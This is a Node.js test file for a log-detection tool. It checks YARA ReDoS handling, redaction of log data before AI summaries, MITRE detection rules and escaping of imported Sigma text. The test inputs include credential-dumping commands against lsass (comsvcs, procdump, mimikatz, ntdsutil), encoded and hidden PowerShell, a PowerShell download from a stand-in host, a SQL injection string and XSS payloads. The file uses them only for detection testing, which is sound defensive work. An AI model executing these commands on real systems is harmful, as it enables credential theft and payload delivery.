/* Audit fixes, January 2027. Usage: node tests/audit_fixes.js [index.html]
 * One check per problem found in the review. Each check failed before its fix. */
const fs=require('fs');
global.localStorage=(function(){var m={};return{getItem:k=>m[k]==null?null:m[k],setItem:(k,v)=>{m[k]=String(v);},removeItem:k=>{delete m[k];}};})();
global.confirm=()=>true; global.alert=()=>{};
function mkEl(){return {setAttribute(){},getAttribute(){return null;},style:{},dataset:{},classList:{add(){},remove(){},toggle(){},contains:()=>false},innerHTML:"",textContent:"",value:"",querySelectorAll:()=>({forEach(){}}),querySelector:()=>null,addEventListener(){},appendChild(){},getContext(){return null;}};}
global.document={getElementById:mkEl,querySelector:mkEl,querySelectorAll:()=>({forEach(){}}),createElement:mkEl,createElementNS:mkEl,addEventListener(){},body:{appendChild(){},style:{}},readyState:"complete"};
global.window={addEventListener(){},scrollTo(){}};global.matchMedia=()=>({matches:false,addEventListener(){}});global.requestAnimationFrame=()=>0;global.fetch=()=>Promise.reject(new Error("offline"));global.AbortController=function(){this.abort=()=>{};this.signal={};};
global.crypto=require('crypto').webcrypto; global.TextEncoder=TextEncoder;
const src=fs.readFileSync(process.argv[2]||'index.html','utf8').match(/<script id="cloudlog-main">([\s\S]*)<\/script>/)[1];
new Function(src+";globalThis.__={parseYara,matchYara,parseAnyLog,runDetections,buildRedactedContext,parseSigma,MITRE_RULES,SKILL_MAP,skillLinksHtml};")();
const T=globalThis.__;
let pass=0,fail=0; const ck=(n,c,x)=>{ if(c) pass++; else { fail++; console.log("  FAIL",n,x||""); } };
const ids=evs=>new Set(T.runDetections(evs).map(d=>d.rule.id));
const web=u=>T.parseAnyLog(`203.0.113.9 - - [15/Jan/2026:10:00:00 +0000] "GET ${u} HTTP/1.1" 404 512 "-" "Mozilla/5.0"`,"auto");
const win=o=>T.parseAnyLog(JSON.stringify([{Computer:"ws1",UtcTime:"2026-01-15 10:00:00",TimeCreated:"2026-01-15T10:00:00Z",...o}]),"auto");
const cmd=c=>win({EventID:1,Image:"C:\\Windows\\System32\\cmd.exe",CommandLine:c,User:"CORP\\bob"});

// 1. YARA: a dangerous regex is rejected, not run
let y=T.parseYara('rule x { strings: $a = /(a+)+$/ condition: $a }'); let t0=Date.now();
ck("yara-redos-no-freeze", T.matchYara(y[0],"a".repeat(40)+"!")===false && Date.now()-t0<200, (Date.now()-t0)+"ms");
ck("yara-redos-marked-rejected", y[0].strings[0].rejected===true);
// 2. YARA condition logic
y=T.parseYara('rule y { strings: $a = "evil" $b = "signed" condition: $a and not $b }');
ck("yara-not", T.matchYara(y[0],"evil only")===true && T.matchYara(y[0],"evil signed")===false);
y=T.parseYara('rule z { strings: $a = "aa" $b = "bb" $c = "cc" condition: $a and ($b or $c) }');
ck("yara-brackets", T.matchYara(y[0],"aa cc")===true && T.matchYara(y[0],"aa")===false);
y=T.parseYara('rule w { strings: $a = "aa" condition: $a and filesize < 100 }');
ck("yara-unknown-condition-no-guess", T.matchYara(y[0],"aa")===false);
// 3. AI summary: no log text, no account names, no full IPs
const leak=T.parseAnyLog(["Jan 15 10:00:00 web01 sshd[1]: Failed password for alice.sharma from 203.0.113.7 port 22 ssh2",
  "Jan 15 10:00:01 web01 app: patient_id=MRN-55321 name=John Doe DOB=1980-02-02"].join("\n"),"auto");
const ctx=JSON.stringify(T.buildRedactedContext(leak,T.runDetections(leak)));
ck("ai-no-username", !/alice|sharma/i.test(ctx), ctx.slice(0,200));
ck("ai-no-full-ip", !/203\.0\.113\.7/.test(ctx));
ck("ai-no-phi-fields", !/MRN|John Doe|1980-02-02/.test(ctx));
// 4. URL text chosen by a remote sender no longer fires host-technique rules
for (const [u,r] of [["/docs/t1055.html","T1055"],["/blog/sleepy-hollow-review","T1055"],["/wiki/t1078","T1078"],["/ransomware-awareness-training","T1486"],["/downloads/lsass-explained.pdf","T1003"]])
  ck("url-does-not-fire-"+r+":"+u, !ids(web(u)).has(r));
ck("web-sqli-still-fires", ids(web("/p?id=1%27%20OR%201=1--")).has("T1190-SQLI"));
// 5. Credential dumping: normal lsass.exe is not an alert; real dumping variants are
ck("lsass-normal-start-quiet", !ids(win({EventID:1,Image:"C:\\Windows\\System32\\lsass.exe",ParentImage:"C:\\Windows\\System32\\wininit.exe"})).has("T1003"));
for (const c of ["rundll32 comsvcs.dll #24 624 l.dmp full","ntdsutil \"ac i ntds\" \"ifm\" \"create full c:\\t\" q q","procdump -ma lsass.exe l.dmp","mimikatz sekurlsa::logonpasswords"])
  ck("cred-dump:"+c.slice(0,24), ids(cmd(c)).has("T1003"));
// 6. PowerShell variants and a benign script
for (const c of ["powershell -ec SQBFAFgA","powershell -e^nc SQBFAFgA","powershell /enc SQBFAFgA","pwsh -enc SQBFAFgA","powershell iwr http://x.example/a -OutFile a.exe","powershell -nop -w hidden -enc SQBFAFgA"])
  ck("ps:"+c.slice(0,28), ids(cmd(c)).has("T1059.001"));
ck("ps-benign-noprofile", !ids(cmd("powershell -NoProfile -File C:\\Scripts\\backup.ps1")).has("T1059.001"));
// 7. Event-based rules
ck("evt-1102", ids(win({EventID:1102,Channel:"Security"})).has("T1070.001"));
ck("evt-104", ids(win({EventID:104,Channel:"System"})).has("T1070.001"));
ck("evt-104-other-channel-quiet", !ids(win({EventID:104,Channel:"Application"})).has("T1070.001"));
ck("evt-4769-rc4", ids(win({EventID:4769,TicketEncryptionType:"0x17",ServiceName:"svc_sql",Status:"0x0"})).has("T1558.003"));
ck("evt-4769-aes-quiet", !ids(win({EventID:4769,TicketEncryptionType:"0x12",ServiceName:"svc_sql",Status:"0x0"})).has("T1558.003"));
ck("evt-4769-machine-quiet", !ids(win({EventID:4769,TicketEncryptionType:"0x17",ServiceName:"WS1$",Status:"0x0"})).has("T1558.003"));
ck("evt-4732-admins", ids(win({EventID:4732,TargetUserName:"Administrators",MemberName:"CN=eve"})).has("T1098"));
ck("evt-4732-normal-group-quiet", !ids(win({EventID:4732,TargetUserName:"Printer Users",MemberName:"CN=eve"})).has("T1098"));
// 8. Brute force needs a time window; IPv6 sources count
const fails=(n,stepSec,ip,user)=>T.parseAnyLog(JSON.stringify(Array.from({length:n},(_,i)=>({EventID:4625,TargetUserName:user?user(i):"bob",IpAddress:ip,LogonType:3,Computer:"dc1",TimeCreated:new Date(Date.UTC(2026,0,15,8,0,0)+i*stepSec*1000).toISOString()}))),"auto");
ck("bf-fast-fires", ids(fails(5,20,"203.0.113.5")).has("T1110"));
ck("bf-slow-hourly-quiet", !ids(fails(10,3600,"203.0.113.5")).has("T1110"));
ck("bf-ipv6-spray", ids(fails(20,5,"2001:db8::5",i=>"u"+i)).has("T1110"));
// 9. Imported Sigma text cannot become markup
const sg=T.parseSigma("title: '<img src=x onerror=alert(1)>Evil'\ndescription: '<svg onload=alert(2)>'\nfalsepositives:\n  - '<b>x</b>'\nlogsource:\n  product: windows\ndetection:\n  sel:\n    CommandLine|contains: whoami\n  condition: sel");
ck("sigma-text-no-angle-brackets", !/[<>]/.test(sg[0].name+sg[0].description+sg[0].falsepositives.join("")));
// 10. Skill map covers every rule, links are escaped
const missing=T.MITRE_RULES.map(r=>r.id).filter(id=>!T.SKILL_MAP[id]);
ck("skill-map-covers-every-rule", missing.length===0, missing.join(","));
ck("skill-links-render", /Investigate with:/.test(T.skillLinksHtml("T1003")) && T.skillLinksHtml("NOPE")==="");
console.log("AUDIT FIXES: PASS "+pass+" / FAIL "+fail);
process.exit(fail?1:0);
